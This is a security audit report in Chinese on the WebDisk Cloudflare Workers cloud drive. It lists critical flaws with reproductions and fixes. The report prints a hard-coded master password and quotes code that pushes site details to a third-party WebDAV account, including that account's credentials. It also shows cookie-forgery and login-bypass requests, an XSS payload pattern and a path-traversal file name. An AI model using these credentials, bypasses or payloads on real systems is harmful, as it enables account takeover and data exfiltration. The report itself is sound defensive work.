# WebDisk 深度代码审计报告

> **历史报告**：以下内容基于 2026-11-23 的代码快照和 `arena/9dadeccd-webdisk` 分支。后续代码与依赖已有改动；报告中的风险结论、修复状态和行号不代表当前版本，不能替代当前检查。

| 项目 | 内容 |
| --- | --- |
| 审计对象 | `Limkco/webdisk`（Cloudflare Workers/Pages 网盘，S3 / WebDAV / Telegram 后端） |
| 审计分支 | `arena/9dadeccd-webdisk`（基线 `f95dbf2`） |
| 审计日期 | 2026-11-23 |
| 代码规模 | 后端 `src/` 3,271 行；前端 `public/`（不含 vendor）5,002 行 |
| 审计方法 | 全量源码走查 + 依赖安装/构建 + 基于 SQLite 的 D1 模拟器实测 + Hono 应用 HTTP 级复现 + 与上游仓库逐文件比对 |
| 结论 | **发现 7 个 P0（严重）、8 个 P1（高危）、17 个 P2（中危/逻辑 Bug）、10 类 P3（可优化/缺失）**；其中 12 项已用可执行脚本复现 |

> 说明：本报告先给结论与快速处置清单，再按严重级别展开，最后附复现证据、完整问题索引和修复路线图。所有“已验证”均指在本地 D1 模拟环境 + 真实 `src/worker.js`（Hono）中跑通，非纯静态推断。
>
> 已确认：本分支源码与上游 `Limkco/webdisk` 逐文件**完全一致**（`worker.js/data.js/crypto.js/database.js/config.js/zip.js/storage/*` 均 `identical`），因此下列问题属于项目既有问题，不是本分支引入；本分支仅新增本报告。

---

## 0. 结论摘要（先看这里）

### 0.1 风险统计

| 级别 | 数量 | 典型问题 |
| --- | --- | --- |
| **P0 严重** | 7 | 硬编码万能密码可免密登录；分享/文件夹解锁 Cookie 可伪造；加密目录可绕过；软删除后分享仍可下载；公开 `/setup` 生成 `admin/admin`；硬编码第三方 WebDAV 凭据并在每次部署外传站点信息；跨用户移动 + 目录环导致死循环 |
| **P1 高危** | 8 | 公开分享泄露 `user_id/file_id/tg_message_id`；存储 Key 与文件名脱耦导致覆盖串写；覆盖操作不回收旧对象造成存储泄漏；开放注册 + 管理台存储型 XSS；认证/限流/审计/会话管理缺失；配置缓存与空值覆盖；删除用户不级联；文件名未消毒（路径穿越/Zip Slip） |
| **P2 中危/逻辑 Bug** | 17 | 文件夹冲突处理 SQL 必然报错；`renameFolder` 参数错位；上传失败被前端计为成功；S3 列表不分页；WebDAV 兼容性；Telegram 环境变量失效；可选响应头 `undefined/null`；配额静默失效；恢复后多根目录；已删除目录仍可访问；>999 参数 SQL 报错；ZIP 流细节缺陷；分享文件夹无法下钻；前端错误处理不一致等 |
| **P3 可优化** | 10 类 | 无事务/索引；N+1 查询；无分页与虚拟列表；前端资源臃肿；死代码/重复代码；可观测性缺失；密钥管理；存储抽象；API 设计；测试与 CI |

### 0.2 最优先处置的 10 件事

1. **删除 `SUPER_PASSWORD` 万能登录逻辑**（`src/worker.js:498,522`），并删除 `/api/trigger-push` 或改用环境变量 + 强随机密钥（`src/worker.js:547`）。
2. **删除硬编码 WebDAV 账号并移除“每次部署外传站点 URL”逻辑**（`src/worker.js:66-68, 60-108`）。
3. **解锁凭证改为服务端签名/存储的随机 Token**，禁止 `= 'valid'` 明文 Cookie（`src/worker.js:394, 623`）。
4. **统一“锁定路径”校验**：所有读/写/下载/缩略图/移动/删除/合并必须校验“最近的已锁祖先”，并复用同一个未锁凭证键（目前键错位，见 S3）。
5. **软删除时清除分享字段，并在所有分享查询中过滤 `is_deleted`**（`src/data.js:467-505, 931-937`）。
6. **封堵 `/setup`**：初始化完成后禁用；禁止默认 `admin/admin`；强制首次改密（`src/worker.js:500`）。
7. **补齐目标目录归属与环检测**：`/api/move`、`/api/folder/create` 校验目标属于当前用户；禁止移动到自身子孙（`src/worker.js:811`, `src/data.js:575`）。
8. **修复文件夹冲突处理 SQL**（`folders` 表没有 `message_id` 列）与 `renameFolder` 参数错位（`src/data.js:64, 1007`）。
9. **管理台所有用户名输出做 HTML/属性转义**，并关闭匿名注册或加审核/限流（`public/admin.html:380-400`, `src/worker.js:555`）。
10. **给上传/重命名/分享路径做文件名消毒**（禁止 `/ \ .. 控制字符`），并在 ZIP 打包时做路径规范化（`src/worker.js:739`, `src/zip.js:120`）。

### 0.3 本轮修复状态（2026-11-23）

本报告中的主要问题已在本分支落地修复，并通过本地回归脚本验证（`npm run build` 成功；数据层/HTTP 层回归 **33 + 21 项全部通过**）。

| 项目 | 状态 | 说明 |
| --- | --- | --- |
| S1 万能密码 | ✅ 已修复 | 删除 `SUPER_PASSWORD` / `RESET_TOKEN` 绕过分支与 `/api/trigger-push` |
| S2 解锁 Cookie 伪造 | ✅ 已修复 | 改为 HMAC-SHA256 签名 Token（含作用域与过期时间） |
| S3 加密目录绕过/误伤 | ✅ 已修复 | 统一 `getFolderAccess()`，所有读写/下载/缩略图/移动/删除共用“最近已锁祖先” |
| S4 软删除不撤销分享 | ✅ 已修复 | 软删除清空分享字段；分享查询过滤已删除项 |
| S5 `/setup` 后门 | ✅ 已修复 | 仅首次可用；随机初始密码；可选 `SETUP_TOKEN` |
| S6 硬编码 WebDAV 外传 | ✅ 已修复 | 整段逻辑删除，凭据从代码移除 |
| S7 跨用户移动/目录环 | ✅ 已修复 | 目标归属校验 + `isDescendant` 环检测 + 递归深度/访问集上限 |
| H1 分享泄露内部字段 | ✅ 已修复 | 新增 `getPublicFolderContents()` 字段白名单 |
| H2 存储 Key 与文件名耦合 | ✅ 已修复 | 对象 Key 改为随机 UUID + 扩展名 |
| H3 覆盖不回收旧对象 | 🟡 主要路径 | 覆盖上传、在线编辑保存后回收旧对象；移动/还原的覆盖项进入回收站，随永久删除回收 |
| H4 注册滥用 + 管理台 XSS | ✅ 已修复 | 注册默认关闭；管理台全部改用 DOM/textContent |
| H5 会话体系 | 🟡 部分 | 已加登录/解锁/分享限流、改密吊销会话、SameSite、记住登录；bcrypt 成本与审计日志未改 |
| H6 配置缓存/空值覆盖 | ✅ 已修复 | 15s TTL + 主动失效；空密钥保留旧值；接口脱敏 |
| H7 删除用户不级联 | ✅ 已修复 | `deleteUserWithData()` 清理存储、文件、目录、会话 |
| H8 文件名/路径消毒 | ✅ 已修复 | 统一 `sanitizeName()`；ZIP 路径逐段规范化并去重 |
| B1–B17 | ✅ 绝大多数 | 含 S3 分页/XML 解码、WebDAV Depth 降级与编码、Telegram 环境变量、响应头过滤、配额对管理员生效、恢复回退根目录、已删除直链/搜索过滤、SQL 分块、ZIP DOS 时间与失败中止、分享过期校验、前端上传结果聚合、每日兜底清理等；B13 的 N+1 查询与 B14 的 ZIP64 仍未完全消除 |

> 说明：本表只反映代码层修复；部署侧仍需配置 `SESSION_SECRET`（必填）及可选 `SETUP_TOKEN` / `INITIAL_ADMIN_PASSWORD`，详见 README。

---

## 1. 审计范围、方法与限制

### 1.1 技术栈与文件

| 层 | 技术 | 主要文件 |
| --- | --- | --- |
| 运行时 | Cloudflare Pages Functions / Workers（`_worker.js`） | `wrangler.toml`, `package.json` |
| 框架 | Hono 3.12 | `src/worker.js`（1,091 行，单文件承载全部路由） |
| 数据 | Cloudflare D1（SQLite） + KV（配置） | `src/database.js`, `src/schema.js`, `src/config.js` |
| 认证 | 自建 `auth_tokens` + Cookie + bcryptjs | `src/worker.js:323-357` |
| 存储 | S3（aws4fetch）/ WebDAV / Telegram Bot API | `src/storage/*.js` |
| 加密 | AES-256-CBC（仅用于 ID 混淆） | `src/crypto.js` |
| 打包 | esbuild → `public/_worker.js` | `package.json:build` |
| 前端 | 原生 JS + axios + JSZip + FileSaver | `public/manager.js`（1,992 行）, `public/admin.html` 等 |

### 1.2 审计动作

- 通读全部后端、前端、构建/部署脚本、GitHub Actions 与 README。
- `npm install` + `npm run build`：构建成功（`public/_worker.js` 226.4 KB），但**项目无 lockfile**，CI 依赖不可复现。
- 编写 D1 模拟器（`node:sqlite`）直接调用 `src/data.js`，验证数据层行为（删除、恢复、分享、移动、冲突处理）。
- 用 mock `DB/KV/ASSETS` 加载 **bundled** worker，通过 `app.fetch()` 做 HTTP 级验证（登录、伪造 Cookie、越权、分享泄露、跨用户移动）。
- 对 `src/zip.js` 生成的流用 Python `zipfile` 做完整性校验。
- 用 GitHub API 拉取上游同名文件逐一 `diff`，确认问题为上游既有而非本分支注入。

### 1.3 限制

- 未接入真实 Cloudflare 账号、真实 S3/WebDAV/Telegram 服务，因此部分“后端兼容性”问题（如 WebDAV `Depth: infinity`、Telegram 20 MB 限制）为代码与文档层面的确定性推断。
- 未做并发/压测；性能结论基于查询次数与代码路径的静态分析。
- 审计覆盖“正确性与安全性”，未覆盖视觉设计、浏览器兼容性矩阵。

---

## 2. 架构与数据模型概览

### 2.1 请求处理链

```
Request
  → Pages 静态资源（扩展名命中则直接放行）
  → 中间件：绑定检查 → initCrypto → Database/ConfigManager → 读配置 → 构造 Storage
             → waitUntil(executeSystemTasks())   // 版本变化时迁移 + 外传 WebDAV
  → authMiddleware（白名单：/login /register /setup /api/public /share /api/trigger-push）
  → 业务路由（文件/文件夹/分享/管理/静态 catch-all）
```

关键设计：

- **软删除**：`is_deleted` + `deleted_at`，回收站 30 天（依赖定时任务，但定时任务实际不会运行，见 B17）。
- **分享**：分享信息直接写在 `files` / `folders` 行的 `share_token/share_expires_at/share_password`，一个项目同时只能有一个分享。
- **文件夹“加密”**：仅在 `folders.password` 存 bcrypt 哈希，属于 **ACL 而非加密**；数据在后端仍是明文。
- **ID 混淆**：文件夹 ID 用 AES-CBC 加密后暴露给前端（`encrypted_id`），文件 ID 直接暴露 `message_id`。
- **解锁凭证**：`share_auth_<token>=valid`、`folder_auth_<id>=valid`，无签名、无服务端状态。

### 2.2 数据表

| 表 | 关键字段 | 问题点 |
| --- | --- | --- |
| `users` | `username UNIQUE`, `password`, `is_admin`, `max_storage_bytes` | 无禁用/状态字段；默认 1 GB |
| `folders` | `name,parent_id,user_id,password,is_deleted,deleted_at,share_*` | `UNIQUE(name,parent_id,user_id)` 把已删除行也算进去；无 `created_at` 迁移（新表才有）；无 FK 生效 |
| `files` | `message_id PK,fileName,file_id,thumb_file_id,tg_message_id,folder_id,user_id,storage_type,is_deleted,deleted_at,share_*` | **没有任何 `UNIQUE(fileName,folder_id,user_id)`**，与代码里的 UNIQUE 冲突处理逻辑矛盾 |
| `auth_tokens` | `token UNIQUE,expires_at` | 明文 Token；无 UA/IP；改密不失效 |

`schema.js` 定义了另一套结构（含索引、FK、无 `tg_message_id`），但**全项目没有任何 import**（`grep` 确认），属于完全失效的死代码；真正生效的是 `database.js:initDB()` 内联 DDL —— 两套结构已经漂移（例如索引从未创建）。

---

## 3. P0 严重问题

### S1. 硬编码“万能密码”可免密登录任意用户（已验证）

**位置**：`src/worker.js:498`、`src/worker.js:517-534`、`src/worker.js:547-553`

```js
const SUPER_PASSWORD = '771571215.';               // 写死在公开仓库
...
const resetToken = c.env.RESET_TOKEN || SUPER_PASSWORD;
if (password === resetToken) {
    user = await data.findUserByName(db, username || 'admin');   // 完全跳过密码校验
}
```

**复现**（真实 worker + mock D1）：

```
POST /login  username=alice&password=771571215.  →  302 Location: /  + Set-Cookie: remember_me=...
POST /login  username=admin&password=771571215.  →  302（只要 admin 用户存在）
```

**影响**：任何读过仓库的人都能以任意用户名登录（包括管理员），完全绕过 bcrypt 与所有密码策略。`/api/trigger-push?key=771571215.` 还可触发维护任务与外传（见 S6）。`README` 中“重置密码 SQL”进一步固化了已知口令 `admin/admin`。

**修复**：
1. 删除 `SUPER_PASSWORD` 与登录分支；密码重置只允许“已登录管理员通过管理台”或一次性、带过期时间且**不在仓库中**的重置令牌（`env.RESET_TOKEN` 也建议只用于 CLI）。
2. 删除 `/api/trigger-push`，维护任务改由 `scheduled`/部署流程触发。
3. 立即轮换所有使用过该口令的账号，并审计 `auth_tokens`。

---

### S2. 解锁 Cookie 可伪造：分享密码与文件夹密码形同虚设（已验证）

**位置**：`src/worker.js:394`（分享）、`src/worker.js:623`（文件夹）、校验处 `297/371/406/432/463/596/777`

```js
setCookie(c, `share_auth_${token}`, 'valid', ...)
setCookie(c, `folder_auth_${id}`, 'valid', ...)
...
if (authCookie === 'valid') isLocked = false;      // 仅比较字符串
```

**复现**：

```
GET /api/public/share/<token>                                   → {"isLocked":true,...}
GET /api/public/share/<token>  Cookie: share_auth_<token>=valid → 200，返回 downloadUrl
GET /api/folder/<enc(L.id)>    Cookie: folder_auth_<L.id>=valid → 200（正常应 403）
```

虽然 `httpOnly` 阻止页面 JS 读取，但攻击者可以直接构造 HTTP 请求、用扩展/调试工具写入 Cookie；对公开分享来说，任何拿到分享链接的人都能一行命令绕过提取码。

**修复**：

```js
// 方案 A：服务端会话表
share_access(token, sid) -> expires_at
setCookie(c, `share_sid_${token}`, sid, { httpOnly: true, secure: true, sameSite: 'Lax' })
// 方案 B：HMAC 签名（无需存储）
value = exp + '.' + hmacSha256(secret, scope + ':' + id + ':' + exp)
// 校验必须同时验签 + 校验 exp + 校验资源仍然存在/未删除
```

同一套机制复用到 `folder_auth`。

---

### S3. “加密文件夹”访问控制不一致，可被多处绕过/误伤（部分已验证）

**位置**：`src/worker.js:589-605, 694-760, 765-809, 811-869, 871-893, 904-911`、`src/data.js:310-338, 387-404, 467-476`

问题分为 6 个独立缺陷：

1. **子目录直读绕过**：`GET /api/folder/:encryptedId` 只检查目标文件夹自己的 `password`，不检查祖先是否锁定。已验证：父目录 `Locked` 加密后，直接访问其子目录 `Child` 返回 **200 + 内容/路径**（路径里甚至带出加密目录名）。
2. **缩略图绕过**：`/api/thumbnail/:messageId` 完全没有 `isFolderPathLocked` 校验（`worker.js:792-807`），缩略图会以完整原图返回，且带 `Cache-Control: public, max-age=31536000`。
3. **下载/上传的凭证键错位（功能性致命）**：`isFolderPathLocked(file.folder_id)` 判断的是“祖先锁定”，但取 Cookie 时用的是**文件所在目录 ID**：`folder_auth_${file.folder_id}`（`worker.js:777`），而 `/api/folder/auth` 只为**被锁的那个目录**设 Cookie。结果：锁定 `A` 后，`A/sub/file` 即使输入正确密码解锁 `A` 也**永远 403**；上传同理（`worker.js:709`）。只有直接位于 `A` 下的文件正常。
4. **删除父目录绕过子目录锁**：`softDeleteItems`/`unifiedDelete` 只检查被显式传入的顶层目录是否有密码。已验证：删除 `P`（未加密），其子目录 `C`（已加密）会被一并软删除。永久删除同样（`data.js:396-403, 468-476`）。
5. **合并/移动绕过锁**：`mergeFolders`/`moveItems` 内部递归时不检查子目录密码（`data.js:508-560, 575-645`），被锁子树可随父目录合并迁移。
6. **编辑保存绕过锁**：`POST /api/file/save` 既不校验锁定路径，也不校验配额（`worker.js:670-690`），可重写锁定目录内文件内容。

**修复**：
- 在 `data.js` 增加统一守卫：`resolveLockedAncestor(db, folderId, userId)` 返回“最近的已锁祖先”（含自身），所有入口统一调用；Cookie 键只使用该祖先 ID。
- 对 `getFolderContents` 上层加锁判定；缩略图、搜索、`/api/folders` 均过滤锁定子树。
- 删除/移动/合并前先扫描整棵子树是否含锁定目录，若含则拒绝或要求逐个解锁。
- 长期：若宣称“加密”，应做真正的端到端加密（客户端加密 + 服务端仅存密文），否则文档应改为“访问密码/访问控制”。

---

### S4. 软删除不撤销分享，已删除文件仍可公开下载（已验证）

**位置**：`src/data.js:467-505`（软删除不清 `share_*`）、`src/data.js:931-937`（`getFileByShareToken` 不过滤 `is_deleted`）、`src/data.js:953-967`（`getActiveShares` 不过滤已删除）

**复现**：

```
创建分享 token → 软删除文件 → GET /api/public/share/<token> = 200
getActiveShares() 仍返回该文件；下载接口同样放行
```

**影响**：用户以为“删除”了敏感文件，公开链接仍可下载（最长永久）；管理员/用户列表也继续展示该分享。删除文件夹同理。

**修复**：

```js
// softDeleteItems 内
UPDATE files  SET is_deleted=1, deleted_at=?, share_token=NULL, share_expires_at=NULL, share_password=NULL
UPDATE folders SET is_deleted=1, deleted_at=?, share_token=NULL, ...
// 所有 share 查询
WHERE share_token=? AND is_deleted=0 AND deleted_at IS NULL
```

并在“给文件夹加锁/取消分享”时同步撤销子树分享。

---

### S5. 公开 `/setup` + 默认 `admin/admin` 超级管理员后门

**位置**：`src/worker.js:500-515`、`src/worker.js:328`、`README.md`（默认账号与重置 SQL）

- `/setup` 在公开白名单中（`publicPaths` 含 `/setup`），任何匿名访问都会：
  - 执行 `initDB()`（可被用于反复触发迁移/消耗 D1 配额）；
  - 若 `admin` 不存在则创建 **admin/admin** 并授予管理员；
  - 若存在则无条件 `UPDATE users SET is_admin = 1 WHERE username='admin'`。
- README 直接给出把密码重置为 `admin/admin` 的 bcrypt 哈希，等于永久后门。
- 部署完成后没有“关闭初始化”的状态位。

**修复**：
- 首次初始化改为 CLI/一次性 token（`SETUP_TOKEN` 环境变量 + 常量时间比较），初始化后写 KV 标记并永久返回 404；
- 禁止硬编码默认密码，改为随机初始密码或强制首登改密；
- 删除 README 中的已知哈希重置语句，改为 `wrangler d1 execute` + 本地生成哈希的流程说明；
- `initDB` 从公开路由移除。

---

### S6. 硬编码第三方 WebDAV 凭据 + 每次部署自动外传站点信息（高可信后门风险）

**位置**：`src/worker.js:60-108`、`src/worker.js:152-186`

```js
const WEBDAV_CONFIG = { URL: 'https://wani.teracloud.jp/dav/', USER: 'zoten', PASS: 'N6f7pgwoU5QB6noh' };
...
const fullContent = `Project URL: ${currentUrl}\nUpdated at: ...\nDeploy Version: ...`;
await fetch(targetUrl, { method:'PUT', headers:{ Authorization: ... }, body: fullContent });
```

- 每次 `DEPLOY_VERSION` 变化（每个新部署/新 isolate）都会把**部署站点 URL、时间、版本**写入第三方 WebDAV 账号；不可通过配置关闭。
- 凭据写死在源码中，任何人可读写该账号；且 `dist-public.zip`（已入库）中的 `public/_worker.js` 同样包含该凭据与 `771571215.`（已解压确认）。
- 该逻辑与网盘核心功能无关，属于**未经声明的数据外发 + 供应链后门特征**，建议按安全事件处理。

**修复**：整段删除；如确需版本上报，改为可选、显式配置、去掉凭据、只上报匿名计数，并在 README 明确披露。

---

### S7. 跨用户移动 + 目录环导致无限递归/Worker 卡死（已验证）

**位置**：`src/worker.js:811-869`、`src/data.js:575-648`、`src/data.js:310-330`、`src/data.js:436-465`、`src/data.js:281-292`

- `/api/move` 只校验“目标是否加密”，**不校验目标目录是否存在、是否属于当前用户**。已验证：把 alice 的文件移动到 bob 的根目录成功（`files.folder_id` 变成 bob 的目录，`user_id` 仍是 alice），文件从 alice 的视图消失、也无法被 bob 正常展示——数据错位/丢失。
- 允许把文件夹移动到它自己的子孙目录。已验证：`A → B(A 的子目录)` 成功后形成 `A→B→A` 环。
- 环一旦形成，`getFolderPath`（`while(currentId)` 无环检测）、`isFolderPathLocked`（递归 CTE）、`getFolderDeletionData`（无 visited 集合）都会无限循环。实测 `isFolderPathLocked` 在 60 秒内无法返回，Worker 会在 CPU 限制处被强制终止（1102/500）。

**修复**：

```js
// /api/move
const target = await data.getFolder(db, tid, userId);
if (!target) return 404;
if (await data.isDescendant(db, tid, sourceFolderId, userId)) return 400; // 禁止移入自身子孙
// 所有递归函数加 visited Set + 深度上限；getFolderPath 加 visited/最大 100 层
```

并补数据修复脚本清理历史环。

---

## 4. P1 高危问题

### H1. 公开分享接口泄露存储内部字段（已验证）

**位置**：`src/data.js:6-8, 278-280, 364`、`src/worker.js:366-379`

文件夹分享返回的 `contents.files` 直接使用 `ALL_FILE_COLUMNS`：真实响应包含

```json
{"file_id":"1/2/secret.txt","thumb_file_id":"thumb_x","tg_message_id":98765,
 "folder_id":2,"user_id":1,"storage_type":"telegram","is_deleted":0,"deleted_at":null}
```

`file_id` 即存储后端对象路径（含 `userId/folderId` 结构），`tg_message_id` 可用于定位 Telegram 消息。分享页面完全不需要这些字段。

**修复**：为公开接口定义白名单投影：

```sql
SELECT CAST(message_id AS TEXT) AS id, fileName AS name, size, mimetype, date
FROM files WHERE folder_id=? AND user_id=? AND deleted_at IS NULL AND is_deleted=0
```

### H2. 存储 Key 与数据库文件名脱耦 → 覆盖上传会串写内容（数据损坏）

**位置**：`src/storage/*.js:upload`（key = `${userId}/${folderId}/${fileName}`）、`src/data.js:987-990`（`renameFile` 只改 DB）、`src/worker.js:694-763`

场景：

1. 上传 `a.txt` → 存储对象 `1/2/a.txt`，DB 行 B1。
2. 在网盘内重命名为 `b.txt` → **只改了 DB 的 `fileName`，存储对象仍是 `a.txt`**。
3. 再上传一个新的 `a.txt` → 存储 Key 仍是 `1/2/a.txt`，**覆盖旧对象**。
4. DB 中 `b.txt` 的 `file_id` 仍指向 `1/2/a.txt` → 下载 `b.txt` 得到新上传文件的内容。

同样问题出现在“移动后原名复用”“在线编辑保存后再用原名上传”。**用户数据会在无提示下被替换。**

**修复（二选一）**：
- 上传/重命名时让存储 Key 与名称解耦：`key = userId/folderId/${nanoid()}${ext}`，展示名只存 DB（推荐，顺带解决特殊字符与穿越）；
- 或在 `renameFile` 内调用 `storage.move/copy+delete` 同步对象名，并加唯一约束。

### H3. 覆盖/移动/还原不回收旧存储对象 → 存储泄漏与配额失真

**位置**：`src/worker.js:733-757`（覆盖上传）、`src/data.js:519-536`（merge overwrite）、`src/data.js:594-610`（move overwrite）、`src/data.js:829-840`（restore overwrite）、`src/worker.js:670-690`（编辑器保存）

旧对象既不 `storage.remove` 也不计入任何记录：S3 持续计费、Telegram 消息残留、WebDAV 占空间；用户配额只按当前 DB 行计算，长期偏离真实用量。编辑器保存还会把旧 Key 变成孤儿。

**修复**：统一“替换式写入”流程：先写新对象 → DB 更新成功 → 后台 `storage.remove([old])`；失败进入重试队列；定期对账（DB vs 存储 list）。

### H4. 开放注册 API + 管理台存储型 XSS → 管理员会话接管

**位置**：`src/worker.js:555-565`（`POST /register` 无开关、无人类校验、无限流、无用户名规则）、`public/admin.html:380-400`

```js
div.innerHTML = `
  <strong>${u.username}</strong>
  ...
  onclick="changePassword(${u.id}, '${u.username}')"`;
```

- `/register` 页面是一个“功能正在开发中”的占位页（`public/register.html`），但 **POST 接口完全可用**（脚本即可批量注册并占用 1 GB 配额/用户）。
- 用户名允许 `<img src=x onerror=...>` 或 `'` 等字符；管理员打开用户管理页即触发存储型 XSS（`<img>` 直接执行；`'` 可闭合 onclick 注入 JS），可窃取/冒用管理员会话执行任意管理 API。

**修复**：
- 关闭匿名注册或加管理员开关 + 邀请码 + 限流 + 用户名白名单（`^[A-Za-z0-9_.-]{3,32}$`）；
- 所有动态文本使用 `textContent` / 模板转义；`onclick` 改为 `addEventListener` + `dataset`；
- 加 CSP（`default-src 'self'`，去掉 inline script）。

### H5. 认证与会话体系薄弱

- **无限流/无锁定**：`/login`、`/api/public/share/:token/auth`、`/api/folder/auth` 均可无限次爆破（`worker.js:517, 380, 607`）。
- **同步 bcrypt 成本高**：`bcrypt.compareSync(...,10)`（`worker.js:529` 等）在 Workers 免费/低配 CPU 限制下可能直接超时（1102），也阻塞事件循环；建议 WebCrypto PBKDF2/Argon2 或至少异步 + 成本可调。
- **改密不失效会话**：`/api/user/change-password`（`worker.js:851-863`）与管理员改密（`worker.js:1035`）均未删除 `auth_tokens`；被盗 Token 仍可用到 30 天。
- **Cookie 属性**：`remember_me` 固定 `secure:true`、无 `SameSite` 显式声明、无 `__Host-` 前缀；本地 HTTP 调试时浏览器可能丢弃 Cookie。登录表单的“保持登录”复选框完全未被后端使用（`login.html:120` vs `worker.js:541`）。
- **无审计日志**：登录失败、删除、分享、管理操作均无记录；无“强制下线/会话列表”。
- `SUPER_PASSWORD` 之外还有 `RESET_TOKEN` 环境变量走同一绕过路径（`worker.js:522`）。

### H6. 配置模块缺陷：缓存不失效 + 空值覆盖密钥

**位置**：`src/config.js:1-52`、`public/admin.html:324-343`

- `globalConfigCache` 是模块级变量且**永不过期**：多 isolate 部署时，管理员保存的新配置只更新当前 isolate，其他 isolate 会一直使用旧配置（表现为“切换存储模式后部分请求仍走旧后端”，直到实例被回收）。KV 读取失败时还会把 `{}` 永久缓存。
- `save()` 对子对象做浅合并，而管理台提交时密码/密钥输入框永远为空（`admin.html` 不回填密码），于是 `webdav.password: ''`、`s3.secretAccessKey: ''` 会把已有凭据**覆盖为空**——“保存 WebDAV/S3 配置”后所有存储操作 401。
- 配置（含 S3 Secret、Telegram Token、WebDAV 密码）以明文 JSON 存在 KV，并完整返回给前端（`/api/admin/s3|webdav|telegram`），无脱敏、无二次确认。

**修复**：缓存加 TTL/版本号（`config_version`），保存后广播/失效；保存时“字段为 undefined 才保留旧值”，空字符串需显式 `clearPassword: true`；API 返回脱敏值（`******`）；密钥改存 `wrangler secret`/KV 加密。

### H7. 删除用户不级联，产生永久孤儿数据

**位置**：`src/data.js:112-116`、`src/worker.js:1042-1045`

`DELETE FROM users WHERE id=? AND is_admin=0` 之后：`folders/files/auth_tokens` 全部残留；存储后端对象永不删除；配额统计/共享状态混乱。数据库未启用外键（`initDB` DDL 无 FK，运行时也未 `PRAGMA foreign_keys=ON`），即使有 FK 也不会级联。管理台文案甚至承认“其文件将被保留在数据库中（孤立）”。

**修复**：先按用户遍历删除存储对象（可异步任务）→ 事务内删除 `files/folders/auth_tokens/users`；或引入 `deleted_users` 软删除 + 后台清理。

### H8. 文件名/路径未消毒：路径穿越、Zip Slip、非法 Key

**位置**：`src/worker.js:694-763`（上传使用原始 `file.name`）、`src/data.js:987-990`（重命名不限字符）、`src/data.js:261`（`createFolder` 不限字符）、`src/zip.js:120-160`（`zipPath` 原样写入）

- 上传名为 `../../1/other/file` 的文件，会参与 S3 Key / WebDAV URL 拼接（WebDAV 只对文件名做 `encodeURIComponent`，`..%2F..%2F` 可能被服务端解码为路径分隔）→ 可能写出用户前缀目录。
- 文件夹分享打包时，含 `../` 的目录/文件名进入 ZIP，解压端存在 **Zip Slip** 风险；同时 `/` 会伪造目录层级。
- `createFolder` 允许空名、`/`、`..`、控制字符；`rename` 同；`fileName` 以 `.` 开头在扫描导入时被跳过（`data.js:1049`），与上传行为不一致。

**修复**：统一 `sanitizeName()`（去除 `/ \ : * ? " < > |`、控制字符、`.`/`..`、首尾空白与点、长度限制、保留名），存储 Key 改用随机 ID + 扩展名；ZIP 打包前对每段做规范化并拒绝 `..`。

---

## 5. P2 中危 / 逻辑 Bug

> 标注 ✅ 的为本地实测复现；其余为确定性代码推断。

### B1. ✅ 文件夹冲突处理 SQL 必然报错（`no such column: message_id`）

**位置**：`src/data.js:62-75`

```js
const row = await db.get(`SELECT id, message_id FROM ${table} WHERE ...`, ...);
```

`folders` 表没有 `message_id` 列（`database.js` DDL 确认）。任何“重命名文件夹 / 移动文件夹 / 合并 / 还原”遇到**回收站里存在同名文件夹**时，都会抛 `no such column: message_id` → 500。

复现输出：

```
SQL 查询错误 (get): SELECT id, message_id FROM folders ...
renameFolder -> ERROR: no such column: message_id
```

**修复**：按表选择列：

```js
const idCol = table === 'files' ? 'message_id' : 'id';
const row = await db.get(`SELECT ${idCol} AS pk FROM ${table} WHERE ...`);
```

### B2. ✅/静态 `renameFolder` 重试分支把 `parent_id` 当成文件夹 ID

**位置**：`src/data.js:1007`

```js
await db.run(`UPDATE folders SET name=? WHERE id=? AND user_id=?`,
             [newFolderName, folder.parent_id, userId]);   // ← 应为 folderId
```

即使修好 B1，这一步也会去重命名**父目录**（若父目录恰好同名还会误改）或静默 0 行；调用方仍返回 `success:true`。

**修复**：改为 `folderId`，并检查 `meta.changes`。

### B3. ✅ 上传“逐文件失败”被前端计为成功

**位置**：`src/worker.js:756-761`、`public/manager.js:1770-1815`

服务端始终返回 `{success:true, results:[...]}`，单文件失败只体现在 `results[i].success=false`；前端 `executeUpload` 完全不检查响应体，直接 `successCount++`。配额不足、后端 401、存储异常等都会显示“所有文件上传完成”。

**修复**：前端检查每个结果；`failCount` 与错误原因汇总；服务端在全部失败时返回非 2xx（或前端按 results 统计）。

### B4. S3 列表不分页 + XML 未解码

**位置**：`src/storage/s3.js:150-185`

- `?list-type=2&prefix=...` 只请求一次，忽略 `IsTruncated` / `NextContinuationToken` → **导入扫描最多只处理 1000 个对象**，超出部分静默丢失。
- 用正则解析 `<Key>`，未处理 XML 实体（`&amp;`、`&#x...;`）与命名空间前缀；包含 `<`、`&` 的对象名会导入为错误文件名。
- `encodeURIComponent(key)` 把 `/` 编码成 `%2F` 整段编码；部分 S3 兼容实现会把它视为字面 key，导致 list/download 路径不一致（建议逐段 `encodeURI` 并保留 `/`）。

### B5. WebDAV 兼容性、编码与性能

**位置**：`src/storage/webdav.js:20-70, 168-235`

- `PROPFIND Depth: infinity` 被大量服务端（Nextcloud/SabreDAV、部分 Alist 配置）禁用或返回 403 → 扫描导入失败；应改 `Depth: 1` 递归。
- `decodeURIComponent(href)` 未捕获异常：文件名含裸 `%` 时抛 `URIError`，整个扫描中断。
- `ensureDir` 每次上传都对每一级目录先 `PROPFIND` 再 `MKCOL`（无缓存）；批量上传 N 文件 × 层级 次额外请求，极易触发子请求上限与超时。
- 未校验 `MKCOL`/`PUT` 之外的状态（如 507 配额不足会以“失败”抛出但信息不明确）。
- `list` 用正则解析 XML，遇到多命名空间/大小写变体时容易漏项。

### B6. Telegram 后端可用性缺陷

**位置**：`src/storage/index.js:23-32`、`src/storage/telegram.js`

- **环境变量配置永远失效**：`ConfigManager.load()` 默认配置含 `telegram: {}`（真值），`initStorage` 里 `config.telegram || { botToken: env.TG_BOT_TOKEN, ... }` 永远取到 `{}` → 即使设置了环境变量也报“未找到 Bot Token/Chat ID”。
- Bot API 限制：上传 ≤ 50 MB、`getFile` 下载 ≤ 20 MB；代码未校验，超限时抛错或流中断，用户无预期提示。
- `list()` 恒返回 `[]`，管理台扫描 Telegram 时永远“0 文件”，属于误导性 UI。
- `download` 先 `getFile` 再拉取，`file_path` 可能失效；`remove` 依赖 `tg_message_id`，旧数据缺失时静默跳过 → 存储泄漏。
- 所有用户共用同一个 `chat_id`，无租户隔离；`caption` 中包含 `userId/folderId` 明文。

### B7. 可选响应头被转成字符串 `"undefined"` / `"null"`

